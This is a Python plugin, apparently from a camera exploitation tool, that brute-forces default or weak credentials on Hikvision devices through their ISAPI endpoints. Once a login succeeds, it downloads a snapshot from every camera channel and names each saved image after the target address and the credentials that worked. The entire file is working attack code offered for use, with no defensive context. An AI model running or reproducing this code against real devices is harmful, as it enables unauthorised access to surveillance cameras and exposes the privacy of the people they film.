import requests
from requests.auth import HTTPDigestAuth
from xml.etree import ElementTree

from loguru import logger

from .base import POCTemplate


class HikvisionWeakPassword(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = config.product['hikvision']
        self.product_version = ''
        self.ref = ''
        self.level = POCTemplate.level.medium
        self.desc = """"""
        self.headers = {'Connection': 'close', 'User-Agent': self.config.user_agent}

    def verify(self, ip, port=80):
        endpoints = [
            "/ISAPI/Security/userCheck",
            "/ISAPI/Version",
            "/ISAPI/System/version",
        ]
        
        for user in self.config.users:
            for password in self.config.passwords:
                # Try digest auth with short timeout to avoid hangs
                for endpoint in endpoints:
                    try:
                        r = requests.get(
                            url=f"http://{ip}:{port}{endpoint}",
                            auth=HTTPDigestAuth(user, password),
                            timeout=min(self.config.timeout, 2),
                            headers=self.headers,
                            verify=False
                        )
                        # Success on /ISAPI/Security/userCheck
                        if endpoint == "/ISAPI/Security/userCheck" and r.status_code == 200:
                            if 'userCheck' in r.text and 'statusValue' in r.text:
                                return ip, str(port), self.product, str(user), str(password), self.name
                        # Success on other endpoints (just 200 status is enough)
                        elif r.status_code == 200:
                            return ip, str(port), self.product, str(user), str(password), self.name
                    except requests.exceptions.Timeout:
                        # Timeout might still indicate valid auth, try next user
                        continue
                    except requests.exceptions.RequestException:
                        continue
                    except Exception:
                        continue
        return None

    def exploit(self, results):
        ip, port, product, user, password, vul = results
        channels = 1
        try:
            res = requests.get(
                f"http://{ip}:{port}/ISAPI/Image/channels",
                auth=HTTPDigestAuth(user, password),
                headers=self.headers,
                timeout=self.config.timeout,
                verify=False
            )
            channels = len(ElementTree.fromstring(res.text))
        except Exception as e:
            logger.error(e)

        # 获取每个通道的图片
        res_list = []
        for channel in range(1, channels + 1):
            url = f"http://{ip}:{port}/ISAPI/Streaming/channels/{channel}01/picture"
            img_file_name = f"{ip}-{port}-channel{channel}-{user}-{password}.jpg"
            res_list.append(
                self._snapshot(url, img_file_name, auth=HTTPDigestAuth(user, password))
            )
        return sum(res_list)


POCTemplate.register_poc(HikvisionWeakPassword)